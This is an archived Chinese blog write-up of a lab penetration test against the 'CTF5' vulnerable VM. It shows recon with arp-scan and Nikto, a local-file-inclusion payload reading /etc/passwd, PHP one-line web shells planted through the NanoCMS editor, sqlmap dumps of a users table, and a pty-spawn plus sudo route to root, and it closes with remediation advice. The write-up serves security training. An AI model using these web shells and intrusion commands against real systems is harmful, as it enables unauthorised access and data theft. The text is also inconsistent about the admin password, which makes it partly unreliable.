---
title: CTF5靶机渗透测试
author: Tubby Little Hero
blog_name: Tubby Little Hero
blog_url: https://tubby-little-hero.github.io/
source_url: https://tubby-little-hero.github.io/2026/02/21/CTF5%E9%9D%B6%E6%9C%BA%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95
published_at: '2026-02-21'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- web渗透
- 实战
summary: CTF5靶机渗透测试
license: 版权归原作者所有
content_hash: sha256:54d1c268e81aaedaa9bc6fc87910e7c369b6ab06ad938cbd84d74f2c1e873bd0
---

> **原文标题**：CTF5靶机渗透测试
> **作者 / 博客**：Tubby Little Hero（[Tubby Little Hero](https://tubby-little-hero.github.io/)）
> **原文链接**：<https://tubby-little-hero.github.io/2026/02/21/CTF5%E9%9D%B6%E6%9C%BA%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95>
> **发布日期**：2026-02-21 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

ctf5 靶机渗透测试

**测试时间**：2026-01-18**测试环境**：局域网靶机（192.168.5.133）**测试目标**：从信息收集到提权至 root 权限的完整渗透闭环

## 一、信息收集

### 1.1 主机发现

通过`arp-scan -l`扫描局域网，定位目标主机：

```
arp-scan -l
```

结果：`192.168.5.133`（MAC 地址：00:0c:29:44:6b:32，归属 VMware）

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=NzBkMGYyZmZjYmVkYmE0YTU2N2E3MThhMmU4NGFjOWFfZ0ptcTZIM2JwZThnaTVrZ3Q1enB3aDNnUzgzczVnRURfVG9rZW46U0owUGJobWR3b21vN014U1dtTWM4S3Fabm5oXzE3NzM5MTcxMjI6MTc3MzkyMDcyMl9WNA)

### 1.2 服务扫描

使用 Nikto 对 80 端口进行 Web 服务扫描：

```
nikto -host 192.168.5.133 -port 80
```

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=ZGI0ZjY1OTA1N2JhMTZjNGUyMWJhNTcyZWZiM2Q0MDBfRmdNSUlCUWp1Y2ZlbXZ2aENsZGxocVV0dWdaVGhRRVRfVG9rZW46UUpJR2JCNjFEb2FNOGR4NlVjbGNrSXU3bjJjXzE3NzM5MTcxMjI6MTc3MzkyMDcyMl9WNA)

核心发现（补充新增信息）：

- Web 服务：`Apache/2.2.6 (Fedora)`（已 EOL，存在大量未修复漏洞）
- 后端语言：`PHP/5.2.4`（极度老旧，无安全防护）
- 敏感路径：`/phpmyadmin`（数据库面板）、`/info.php`（phpinfo 信息泄露）、`/mail`（SquirrelMail）、`/data`（NanoCMS 后台目录）
- 漏洞点：HTTP TRACE 开启、文件包含漏洞（LFI/RFI）、`#wp-config.php#`凭证泄露、目录索引开启

### 1.3 文件包含获取的信息

通过文件包含漏洞读取`/etc/passwd`（路径：`/index.php?page=../../../../etc/passwd%00`），获取系统用户列表：

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=MThlMWFkYmY1MmJmZmE5MWRlNWFmYzJkZWJhZWU1ZmRfU29NM0xiVGdtc2NUaG1XUWtqb0RyaERSRWdQWHFtWlRfVG9rZW46RHVTWWJURjJxb1NkUEl4YWJWamMyaWNtbmtkXzE3NzM5MTcxMjI6MTc3MzkyMDcyMl9WNA)

```
root:x:0:0:root:/root:/bin/bash
andy:x:502:502:Andrew Carp:/home/andy:/bin/bash
apache:x:48:48:Apache:/var/www:/sbin/nologin
```

但没用

### 1.4框架nday

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=N2VjOTQzYTc0N2U2YmRlODgyZTgyNDU1OTNkNDFmYWZfMlJMUGtRMndCcFlnb3BlWG1CQkNQbFhPWWdRMDcxWVZfVG9rZW46V0wzY2JVRzNtb09qZ3B4aVNLNWNoUnZablVjXzE3NzM5MTcxMjI6MTc3MzkyMDcyMl9WNA)

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=NGUwNjdjMGU2NTYxOThjMWIzNWNkYWUzZTYzN2ZlZjRfczVwQU0waWpWTDBjSExOMUtBVFZwVHRJaW8wV3FWVk1fVG9rZW46WHNvemJyZ1pGb015eVN4UjN5bWNpc1pNbnZiXzE3NzM5MTcxMjI6MTc3MzkyMDcyMl9WNA)

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=ZDEzOWZiMTA4NTJiZTQwMTQwMjFhYTAzZDY0OTI0YmJfdnBTd1dwcHBRSnF1ck90S2oweGt3Sk5oeWxRUmtGSmRfVG9rZW46R1p6V2JiTUxobzhvVGZ4NnBFa2M0Ykg4blBFXzE3NzM5MTcxMjI6MTc3MzkyMDcyMl9WNA)

这个有用

## 二、漏洞利用

### 2.1 一句话木马/远程代码执行

从目标`/data/pagesdata.txt`获取 PHP 序列化配置文件，解析出后台凭证：

```
a:12:{...s:8:"username";s:5:"admin";s:8:"password";s:32:"9d2f75377ac0ab991d40c91fd27e52fd";...}
```

- MD5 密文破解：`9d2f75377ac0ab991d40c91fd27e52fd` → 明文`nannon`
- 后台路径：`http://192.168.5.133/~andy/data/nanocmsmin.php`

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=MjY0ZjYzMTA1N2ZmYTdiYzMyMzZlZmVlOTZhMDQ3YTZfWTFSQ2Z4TmczeDBJbzBRRFl2WDNmazUxUUQ5aTdlM0dfVG9rZW46TTMxY2JHVG5lb2lXa0V4NnNTb2NJV2ZlbmNiXzE3NzM5MTcxMjI6MTc3MzkyMDcyMl9WNA)

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=YTUyNmExMDJjN2Q1ZjhmNWYwNjRhYTg5YTRiZjJiNTBfNnpxejNNbmJFa3pYUnlvY2xYNFBvd2Mxd0NiZlRMYm9fVG9rZW46U0ZqdmI0VHFnbzJqRHN4YXk5SWNaYVNCbmtoXzE3NzM5MTcxMjI6MTc3MzkyMDcyMl9WNA)

### 2.2 后台登录与 Webshell 上传

通过`admin/admin123`登录 NanoCMS 后台（`/data/nanocmsmin.php`），在 “编辑内容” 功能中插入两种 Webshell：

1. GET 型命令执行验证：

```
<?php system($_GET['cmd']); ?>
```

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=OTQyZTM5ODU2MTZmMTVmYzM5NWQzMjFiZTVkZTlhYWJfSmpKdXV0RVJ0bmZZU3ZoQVQ5VVdQYU9DdTdRTDVnV1dfVG9rZW46TnlEQmJrMTdCb29zWGR4U0I4dGNicms3bndjXzE3NzM5MTcxMjI6MTc3MzkyMDcyMl9WNA)

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=ZjQwM2E3OGQ2NmZkMmEzZmVjYjU3NzAxNDdkM2QwOTNfajlKOEtnQlpaVm5TZ05hcEd2TUFvZGhhb0pJNnl6emRfVG9rZW46UFF1QWJaS3Rwb05nNXh4VjJ6Z2NJWkozbjJkXzE3NzM5MTcxMjI6MTc3MzkyMDcyMl9WNA)

可行

1. POST 型一句话木马：

```
<?php @eval($_POST['cmd']); ?>
```

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=YzE2ZTJmMTU2NjFjNWQwM2E1MWMxNDk1NjhlY2E1YzhfR0p6RlNteFVwajBKZ3NieUdQR0M0eXEycnlKZ2ZpWUJfVG9rZW46Q3RjamIwakVvb0U2QTZ4VXFBQWNZZThHbmhiXzE3NzM5MTcxMjI6MTc3MzkyMDcyMl9WNA)

保存后验证执行：

用蚁剑直接连接

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=ZjhhOWYxNjgxZGNlMDNjMTUyYTczZmEzODg2YTk5YWNfdkJjYTFEUHJYazEyQW51bmJDb3lZYzVTdTA4dW1xcHZfVG9rZW46THZUUGJScUpYb3Y1S014ekxkemNwcU9wbjNkXzE3NzM5MTcxMjI6MTc3MzkyMDcyMl9WNA)

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=OGU2ZTdlZGUwNTNmMjFhOTJlZDA2OGMxMTEzNjE5ZGRfWUt5VzVzdkliUW0yZzJqcTlxMjhQNURBR2hLNEl0NlhfVG9rZW46SzJDUWJEdjl1b29JRWF4bjZqOWNGdk95bkVmXzE3NzM5MTcxMjI6MTc3MzkyMDcyMl9WNA)

进去之后用 `uname -a` 找到版本信息应该可以用版本内核提权

或者直接 `grep -R -i pass /home/*` 扫描一下根目录下有“pass”字段的文件

真的找到一个

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=MDIwY2IyODU1ZDg1MWNlN2IxMjJhYWIwMTE3YmJlMzdfWUpDU1dXWTJ1NXhaRHQ3Nm9zdEN2TVZyWmY3MWhRQ0pfVG9rZW46V1d5QmJkNW9Lb0V0Ykp4dHkxR2NwR1BEbnVlXzE3NzM5MTcxMjI6MTc3MzkyMDcyMl9WNA)

进这个文件看一下

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=MGU4M2QyNDc1NDAxZGZlNGQxMDFiOGI1YzZkYjhjNTdfb3RRMDVoSE11bEVSUTRkZ01rWUo0VHdIcXRoamg3dnJfVG9rZW46WkdGNWJhdDFEb0ZhOWd4SHZZRWM1elMybnJmXzE3NzM5MTcxMjI6MTc3MzkyMDcyMl9WNA)

发现里面有密码，等会提权就可以一步搞定了

### 2.3 sql 注入

在这个主页面，用 ’ 测试一下，发现报错，说明存在 sql 注入

直接 sqlmap 搞就完事

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=MGRmZDc5ZWRiYWIzNjNhZmY4YjBhZTE0NzJjZDYzMGNfYmJ0VUhUaHFQN1JBWmNCMVZhS2lzd25waUhiY3NFbWlfVG9rZW46QTFRU2JEQjlSb3pGTER4eVIxY2NlNGtxbndjXzE3NzM5MTcxMjI6MTc3MzkyMDcyMl9WNA)

通过 BurpSuite 抓取表单请求，把它保存到 flag.txt 使用 sqlmap 测试注入：

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=OWEzNzhkNjMxNmI2ZDVkNmIyNTE1MDcyNWZmODBhZWJfMGFBeVd0ZWtpUEVqM3FoMHo4VVJDTnhsMkhwVWtjN0xfVG9rZW46Q3lxMGJqRkpTb2Exd1F4cFZ3eGNCdXdUbmpiXzE3NzM5MTcxMjI6MTc3MzkyMDcyMl9WNA)

```
sqlmap -r flag.txt
```

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=YmUyYThhN2ZlMWMxNTc2ZTM2YmQzMjc2MmM5Njc1MjVfUlJhQlhPNHNWaWxRSWpQTXFvYnQzcUdqMkFTd0hySmRfVG9rZW46WkNYV2JDNzZSb2h6WTN4QTVBdWN4b2NSbkZlXzE3NzM5MTcxMjI6MTc3MzkyMDcyMl9WNA)

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=N2U2NzBkODllNjliYjZkNWFmOWUzZTBiOTMwM2U1OTlfelQ5QkU4eGdqQTgxNVBad1NTY2J4S3NFS2syTFVzQ3lfVG9rZW46VDJoZ2I4TXdnb2VTVUl4elJyamNkOFhKbmlmXzE3NzM5MTcxMjI6MTc3MzkyMDcyMl9WNA)

验证结果：

- 后端数据库：MySQL 4.1
- 注入点：POST 参数`name/email/phone`（单引号字符型注入）
- 可通过注入读取数据库所有数据

之后可以通过 `sqlmap -r flag.txt -D drupal -T users -dump` 获取用户列表里面的数据

到时候可以登录 /events 页面

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=YTc1MzM4MmNhNjUwZDNiOTk5ZTQ4ZWMzYmUyMDI1NTVfTlhZSkM0WkhudkdUU0ZEUDlKNU9pblhxdzhCanRSZGFfVG9rZW46R3owb2JMcnVkb0NNQ1h4YVZCM2NhOUxhbmJiXzE3NzM5MTcxMjI6MTc3MzkyMDcyMl9WNA)

events界面用它登录

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=ZTQ5YjYyNjVjMjk4Zjg1NWZmNTJjY2I4NmM4ZjhkZjFfMTJ0NXNvSDlWM3lZam03c2dLYnBZR2VYZktDdWFTRVZfVG9rZW46V0RHcGJZcEdVb2FIcU54SjAzOGNTYUR3bk5mXzE3NzM5MTcxMjI6MTc3MzkyMDcyMl9WNA)

### 2.4 xss

在这个页面存在存储型 xss

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=M2JmZDUxNTVkN2Q2NGVmYzlhZjIxNjY2Mjc3Mjc5MTVfdzJVUGJGT0ZtbDF2MVh1d2k5djI1MUt6TDhzdHd5R2JfVG9rZW46Q21hTmJIdkNkb2tFMVN4ZHpkUmNUajBCblVoXzE3NzM5MTcxMjI6MTc3MzkyMDcyMl9WNA)

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=MTAwMDkzMzE3ZGY4YjAxMGUyODJmNzUwMzhlODRmYWNfZDZkSkdJZVFLYlF5N0JDWXBETkV0QzlOWDViQ1Vvc2tfVG9rZW46TG15N2JkM2Zob0lWOHp4QkZmeWNnbklobjZlXzE3NzM5MTcxMjI6MTc3MzkyMDcyMl9WNA)

在events页面登录进去之后有许多 交互的框

一定有 xss 我就不试了

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=ZTYwY2VkZjNmMWI4MmE4NzY2YTg4N2RkYzM1MTM3OTNfTk5zdURRY25UZ0JwbEZURER3OHd3QU1Ucnd1NldQOWVfVG9rZW46VWVLSGJRQ3E0b2pnaDF4NXhmV2N4OElNbmhjXzE3NzM5MTcxMjI6MTc3MzkyMDcyMl9WNA)

## `三、权限提升`

### 3.1 绕过 TTY 限制提权

当前 Webshell 为`apache`用户的非交互式终端，执行`su/sudo`时提示`tty`限制，通过以下命令绕过：

```
# 创建交互式TTY终端
python -c 'import pty;pty.spawn("/bin/bash")'
# 提权至root（apache用户免密sudo）sudo su
```

提权成功后，获取`root`权限（终端提示符变为`#`），可执行任意系统命令（如`uname -a`返回系统版本`Linux localhost.localdomain 2.6.23.1-42.fc8`）。

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=NTY0NmFkMDNjODdkZTEzMjllMmI4NTUwYWVkYzJmMDhfTzN0VEFLdFdReFVGQVR0T1RFZlZIU0VpVGZTVzFrMThfVG9rZW46VGkyV2JsVFpVb3pxTFp4Y09veWNwT0k5bm5oXzE3NzM5MTcxMjI6MTc3MzkyMDcyMl9WNA)

再用上面得到的密码 `su`提权得到 root 权限

## 四、渗透结果

### 4.1 最终权限

- 已获取目标服务器`root`权限，可读写所有文件、执行任意系统命令
- 已读取系统敏感文件：`/etc/passwd`（用户列表）、`/etc/shadow`（密码哈希）

### 4.2 靶机核心漏洞总结

| 漏洞类型 | 风险等级 | 利用结果 |
| --- | --- | --- |
| 未授权访问（后台） | 高危 | 登录后台并上传 Webshell |
| 文件包含漏洞（LFI/RFI） | 致命 | 读取系统敏感文件、获取权限 |
| 配置文件泄露 | 高危 | 获取管理员凭证 |
| 服务版本过旧 | 致命 | 漏洞无补丁可直接利用 |
| SQL 注入 | 高危 | 读取数据库数据 |

## 五、修复建议

1. **服务升级**：将 Apache/PHP 升级至当前稳定版本（如 Apache 2.4.54、PHP 8.2）
2. **权限加固**：
   1. 限制`apache`用户的 sudo 权限，禁用免密配置
   2. 对`/data/pages`等目录设置最小权限（避免 0777）
3. **漏洞修复**：
   1. 关闭 HTTP TRACE 方法
   2. 过滤用户输入，修复文件包含、SQL 注入漏洞
4. **敏感信息保护**：
   1. 移除`/info.php`等测试文件
   2. 加密存储密码（使用加盐哈希）
   3. 限制`/phpmyadmin`等敏感路径的访问权限
